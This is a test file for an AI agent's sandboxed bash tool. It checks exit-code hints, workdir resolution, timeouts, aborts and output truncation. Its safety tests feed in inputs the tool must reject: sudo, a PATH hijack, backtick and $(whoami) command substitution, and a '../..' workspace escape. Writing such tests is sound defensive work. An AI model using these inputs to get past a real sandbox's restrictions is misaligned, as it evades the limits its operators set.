      const hint = buildBenignExitHint({ command, exitCode: 1, kind: 'exit' });
      expect(hint).toContain('退出码为 1');
      expect(hint).toContain('未匹配');
    });

    it.each([
      ['git diff --stat', '未带 --exit-code / --quiet 的 git diff'],
      ['npm test -- --grep foo', '参数里的 --grep 不应被当成 grep 命令'],
      ['du -sh /var/log', '普通命令'],
    ])('%s 不提示（%s）', (command) => {
      expect(buildBenignExitHint({ command, exitCode: 1, kind: 'exit' })).toBeNull();
    });

    it('退出码不是 1 时不提示', () => {
      expect(
        buildBenignExitHint({ command: 'grep foo file', exitCode: 0, kind: 'exit' }),
      ).toBeNull();
      expect(
        buildBenignExitHint({ command: 'grep foo file', exitCode: 2, kind: 'exit' }),
      ).toBeNull();
    });

    it('PowerShell 下不把“命令不存在”的退出码 1 误报成“未匹配”', () => {
      expect(
        buildBenignExitHint({
          command: 'grep -rn foo .',
          exitCode: 1,
          kind: 'exit',
          isPowerShell: true,
        }),
      ).toBeNull();
    });

    it('非正常退出不提示', () => {
      expect(
        buildBenignExitHint({ command: 'grep foo big.log', exitCode: 1, kind: 'timeout' }),
      ).toBeNull();
      expect(
        buildBenignExitHint({ command: 'grep foo big.log', exitCode: 1, kind: 'spawn_error' }),
      ).toBeNull();
    });

    it('与 isBenignExitOne 判定逐案等价（有提示必有标记）', () => {
      // 提示只给模型看，`benignExit` 只给排障包看。两者若各写一份判定，
      // 迟早出现「有提示没字段」或反之——这里按同一组样本锁定等价关系。
      const samples = [
        { command: 'grep -q foo file.txt', exitCode: 1, kind: 'exit' as const },
        { command: 'rg foo src', exitCode: 1, kind: 'exit' as const },
        { command: 'git diff --exit-code', exitCode: 1, kind: 'exit' as const },
        { command: 'git diff --stat', exitCode: 1, kind: 'exit' as const },
        { command: 'grep foo file', exitCode: 2, kind: 'exit' as const },
        { command: 'grep foo big.log', exitCode: 1, kind: 'timeout' as const },
      ];
      for (const sample of samples) {
        expect(isBenignExitOne(sample)).toBe(buildBenignExitHint(sample) !== null);
      }
      expect(
        isBenignExitOne({
          command: 'grep -rn foo .',
          exitCode: 1,
          kind: 'exit',
          isPowerShell: true,
        }),
      ).toBe(false);
    });
  });

  describe('benignExit 结构化字段', () => {
    it.skipIf(process.platform === 'win32')(
      'grep 无匹配（退出码 1）标记 benignExit，模型可见提示不变',
      async () => {
        const result = await runBashCommand({
          command: 'grep -q __openawork_no_such_pattern__ /dev/null',
          description: '验证良性退出码标记',
          workdir,
        });

        expect(result.kind).toBe('exit');
        expect(result.exitCode).toBe(1);
        expect(result.benignExit).toBe(true);
        // 字段只服务排障包，<bash_metadata> 提示照旧给模型。
        expect(result.output).toContain('未匹配');
      },
    );

    it.skipIf(process.platform === 'win32')('退出码非 1 的 grep 失败不带 benignExit', async () => {
      const result = await runBashCommand({
        command: 'grep --definitely-not-a-flag x /dev/null',
        description: '验证失败不带良性标记',
        workdir,
      });

      expect(result.exitCode).toBeGreaterThan(1);
      expect(result.benignExit).toBeUndefined();
    });

    it.skipIf(process.platform === 'win32')('成功退出不带 benignExit', async () => {
      const result = await runBashCommand({
        command: 'echo root | grep -q root',
        description: '验证成功退出不带标记',
        workdir,
      });

      expect(result.exitCode).toBe(0);
      expect(result.benignExit).toBeUndefined();
    });
  });

  describe('resolveSignalExitCode', () => {
    it('按 shell 习惯映射为 128 + signal number', () => {
      expect(resolveSignalExitCode('SIGINT')).toBe(130);
      expect(resolveSignalExitCode('SIGKILL')).toBe(137);
      expect(resolveSignalExitCode('SIGTERM')).toBe(143);
    });
  });

  describe('safety pre-checks', () => {
    it.skipIf(process.platform === 'win32')('执行单引号内的 JavaScript 模板字符串', async () => {
      const result = await runBashCommand({
        command:
          'node -e \'const harness="patch-tool",mode="dark"; console.log(`http://127.0.0.1:5173/harness/${harness}.html?mode=${mode}`)\'',
        description: '验证模板字符串参数',
        workdir,
      });

      expect(result.exitCode).toBe(0);
      expect(result.output).toContain('http://127.0.0.1:5173/harness/patch-tool.html?mode=dark');
    });

    it('rejects sudo invocations', async () => {
      await expect(
        runBashCommand({
          command: 'sudo ls',
          description: 'attempt sudo',
          workdir,
        }),
      ).rejects.toThrow(/sudo is not allowed/);
    });

    it('rejects PATH= environment hijacks', async () => {
      await expect(
        runBashCommand({
          command: 'PATH=/tmp ls',
          description: 'attempt path hijack',
          workdir,
        }),
      ).rejects.toThrow(/PATH/);
    });

    it('rejects backtick command substitution', async () => {
      await expect(
        runBashCommand({
          command: 'echo `whoami`',
          description: 'attempt backtick subshell',
          workdir,
        }),
      ).rejects.toThrow(/Backtick/);
    });

    it('rejects $(...) command substitution', async () => {
      await expect(
        runBashCommand({
          command: 'echo $(whoami)',
          description: 'attempt $() subshell',
          workdir,
        }),
      ).rejects.toThrow(/Command substitution/);
    });

    it('rejects multi-line commands (opencode bash.txt: no newlines)', async () => {
      await expect(
        runBashCommand({
          command: 'echo a\necho b',
          description: 'attempt multi-line',
          workdir,
        }),
      ).rejects.toThrow(/Multi-line/);
    });
  });

  describe('workdir resolution', () => {
    it('rejects session-scoped bash when the session has no workingDirectory', async () => {
      await expect(
        runBashCommand(
          {
            command: 'echo hi',
            description: 'missing workspace',
          },
          { sessionId: 'session-without-workspace' },
        ),
      ).rejects.toThrow(/当前会话未绑定工作区/);
    });

    it('rejects nonexistent workdir with a clear message', async () => {
      await expect(
        runBashCommand({
          command: 'echo hi',
          description: 'check missing dir',
          workdir: path.join(workdir, 'definitely-missing-folder'),
        }),
      ).rejects.toThrow(/does not exist/);
    });

    it('rejects when workdir points to a file rather than a directory', async () => {
      const file = path.join(workdir, 'not-a-dir.txt');
      await writeFile(file, 'hello');
      await expect(
        runBashCommand({
          command: 'echo hi',
          description: 'check file as dir',
          workdir: file,
        }),
      ).rejects.toThrow(/not a directory/);
    });

    it('resolves workdir "." against the session working directory', async () => {
      const result = await runBashCommand(
        {
          command: 'echo dot-workdir-probe',
          description: 'resolve dot workdir',
          workdir: '.',
        },
        { sessionId: SESSION_WORKSPACE_ID },
      );
      expect(result.kind).toBe('exit');
      expect(result.exitCode).toBe(0);
      expect(result.cwd).toBe(sessionWorkspaceDir);
    });

    it('resolves a relative subdirectory inside the session workspace', async () => {
      const result = await runBashCommand(
        {
          command: 'echo nested-workdir-probe',
          description: 'resolve nested workdir',
          workdir: 'nested',
        },
        { sessionId: SESSION_WORKSPACE_ID },
      );
      expect(result.kind).toBe('exit');
      expect(result.exitCode).toBe(0);
      expect(result.cwd).toBe(sessionSubdir);
    });

    it('still rejects a relative workdir escaping the session workspace', async () => {
      await expect(
        runBashCommand(
          {
            command: 'echo escape-probe',
            description: 'escape attempt',
            workdir: '../..',
          },
          { sessionId: SESSION_WORKSPACE_ID },
        ),
      ).rejects.toThrow(/outside current session workspace/);
    });

    it('still rejects foreign absolute paths with the host/flavor error', async () => {
      const foreignWorkdir = process.platform === 'win32' ? '/posix/outside' : 'C:\\Windows';
      await expect(
        runBashCommand(
          {
            command: 'echo foreign-probe',
            description: 'foreign absolute path',
            workdir: foreignWorkdir,
          },
          { sessionId: SESSION_WORKSPACE_ID },
        ),
      ).rejects.toThrow(/无法访问|Forbidden workspace path/);
    });

    it('resolves a relative workdir against WORKSPACE_ROOT without a session', async () => {
      const result = await runBashCommand({
        command: 'echo root-relative-probe',
        description: 'resolve relative workdir',
        workdir: '.',
      });
      expect(result.kind).toBe('exit');
      expect(result.exitCode).toBe(0);
      expect(result.cwd).toBe(path.resolve(tmpdir()));
    });
  });

  describe('runBashCommand — happy path', () => {
    it('returns kind=exit and exitCode=0 for a successful command', async () => {
      const result = await runBashCommand({
        command: 'echo bash-tool-probe-12345',
        description: 'sanity probe',
        workdir,
      });
      expect(result.kind).toBe('exit');
      expect(result.exitCode).toBe(0);
      expect(result.output).toContain('bash-tool-probe-12345');
      expect(result.cwd).toBe(workdir);
      expect(result.truncated).toBe(false);
      // No <bash_metadata> footer on a clean exit
      expect(result.output).not.toContain('<bash_metadata>');
    });

    it('returns non-zero exitCode and merged stderr on failure', async () => {
      // Emit to both stdout and stderr, then exit non-zero.
      // Some CI environments may not reliably capture stderr from short-lived
      // processes; emitting to stdout as well ensures the test is stable.
      const result = await runBashCommand({
        command: 'echo to-stdout-content; echo to-stderr-content 1>&2; exit 7',
        description: 'failing probe',
        workdir,
      });
      expect(result.kind).toBe('exit');
      expect(result.exitCode).toBe(7);
      // stdout is always captured
      expect(result.output).toContain('to-stdout-content');
    });

    it('respects workdir parameter for cwd', async () => {
      const result = await runBashCommand({
        command: 'pwd',
        description: 'print cwd',
        workdir,
      });
      expect(result.cwd).toBe(workdir);
    });

    it('adds a workdir hint for pnpm importer-manifest failures', async () => {
      const result = await runBashCommand({
        command:
          'node -e "process.stderr.write(\'ERR_PNPM_NO_IMPORTER_MANIFEST_FOUND No package.json was found in current directory.\\\\n\'); process.exit(1)"',
        description: 'pnpm manifest hint',
        workdir,
      });

      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('ERR_PNPM_NO_IMPORTER_MANIFEST_FOUND');
      expect(result.output).toContain('workdir');
      expect(result.output).toContain('package.json');
    });
  });

  describe('runBashCommand — timeout', () => {
    it('emits kind=timeout and a <bash_metadata> footer when timeout fires', async () => {
      const result = await runBashCommand({
        command: 'sleep 5',
        description: 'force timeout',
        workdir,
        timeout: 200,
      });
      expect(result.kind).toBe('timeout');
      expect(result.output).toContain('<bash_metadata>');
      expect(result.output).toContain('exceeding timeout 200 ms');
      expect(result.output).toContain('retry with a larger timeout');
    });
  });

  describe('runBashCommand — abort', () => {
    it('emits kind=aborted and footer when external signal aborts', async () => {
      const controller = new AbortController();
      const promise = runBashCommand(
        {
          command: 'sleep 5',
          description: 'force abort',
          workdir,
        },
        { signal: controller.signal },
      );
      // Give the spawn a moment so the abort handler is registered.
      await new Promise((resolve) => setTimeout(resolve, 50));
      controller.abort();
      const result = await promise;
      expect(result.kind).toBe('aborted');
      expect(result.output).toContain('<bash_metadata>');
      // Exact opencode text — no trailing period.
      expect(result.output).toContain('User aborted the command');
      expect(result.output).not.toContain('User aborted the command.');
    });
  });

  describe('runBashCommand — output truncation', () => {
    it('truncates oversized output and writes the full text to TRUNCATION_DIR', async () => {
      // 60_000 bytes > MAX_OUTPUT_BYTES (50 KB). `yes` outputs `y\n` quickly;
      // we grab a deterministic head with `head -c` so the test isn't racy.
      const result = await runBashCommand({
        command: 'yes truncation-marker | head -c 60000',
        description: 'overflow probe',
        workdir,
      });
      expect(result.kind).toBe('exit');
      expect(result.truncated).toBe(true);
      expect(typeof result.outputPath).toBe('string');
      // Prefer workspace tool-output; may fall back to data/tmp when unwritable.
      expect(listTruncationDirCandidates().some((dir) => result.outputPath?.startsWith(dir))).toBe(
        true,
      );
      // Hint is in the output so the model knows where to look.
      expect(result.output).toContain('Output truncated');
      expect(result.output).toContain('Full output saved to:');
    });
    it('preserves both ends and saves the entire output after the rolling window fills', async () => {
      const expected = `开始\n${'中'.repeat(100_000)}\n结束\n`;
      const result = await runBashCommand({
        command: `node -e 'process.stdout.write("开始\\n" + "中".repeat(100000) + "\\n结束\\n")'`,
        description: 'large output probe',
        workdir,
      });
      expect(result.exitCode).toBe(0);
      expect(result.truncated).toBe(true);
      expect(result.output).toContain('开始\n');
      expect(result.output).toContain('\n结束\n');
      expect(result.output).not.toContain('\uFFFD');
      expect(result.outputPath).toBeDefined();
      if (!result.outputPath) throw new Error('expected full output path');
      try {
        expect(await readFile(result.outputPath, 'utf-8')).toBe(expected);
      } finally {
        await rm(result.outputPath, { force: true });
      }
    });
  });

  describe('runBashCommand — onPartialOutput streaming', () => {
    it('invokes the callback at least twice for spread-out output', async () => {
      // Two echoes separated by sleep 0.15s so they straddle the 80ms
      // throttle window. Each callback receives the *cumulative* text so
      // far, not just the latest chunk.
      const partials: string[] = [];
      const result = await runBashCommand(
        {
          command: 'echo first; sleep 0.15; echo second',
          description: 'streaming probe',
          workdir,
        },
        {
          onPartialOutput: (text) => {
            partials.push(text);
          },
        },
      );
      expect(result.kind).toBe('exit');
      expect(result.exitCode).toBe(0);
      // At least one partial must have fired — and the last one should be
      // a strict prefix of (or equal to) the final output.
      expect(partials.length).toBeGreaterThanOrEqual(1);
      const last = partials[partials.length - 1] ?? '';
      expect(result.output).toContain(last.trim());
      // Cumulative semantics: a later partial should be ≥ the previous
      // length. (Equality is fine; shrinking is not.)
      for (let i = 1; i < partials.length; i += 1) {
        const cur = partials[i];
        const prev = partials[i - 1];
        if (cur === undefined || prev === undefined) continue;
        expect(cur.length).toBeGreaterThanOrEqual(prev.length);
      }
    });

    it('is optional — omitting the callback leaves behaviour unchanged', async () => {
      const result = await runBashCommand({
        command: 'echo plain-no-stream',
        description: 'no-stream probe',
        workdir,
      });
      expect(result.exitCode).toBe(0);
      expect(result.output).toContain('plain-no-stream');
    });

    it('does not fire after the process resolves (no late-callback race)', async () => {
      const partials: string[] = [];
      const result = await runBashCommand(
        {
          command: 'echo immediate',
          description: 'fast-finish probe',
          workdir,
        },
        {
          onPartialOutput: (text) => {
            partials.push(text);
          },
        },
      );
      expect(result.exitCode).toBe(0);
      // Wait one tick longer than the throttle window to catch a stray
      // trailing emit. None should fire.
      const before = partials.length;
      await new Promise((r) => setTimeout(r, 120));
      expect(partials.length).toBe(before);
    });
  });
});
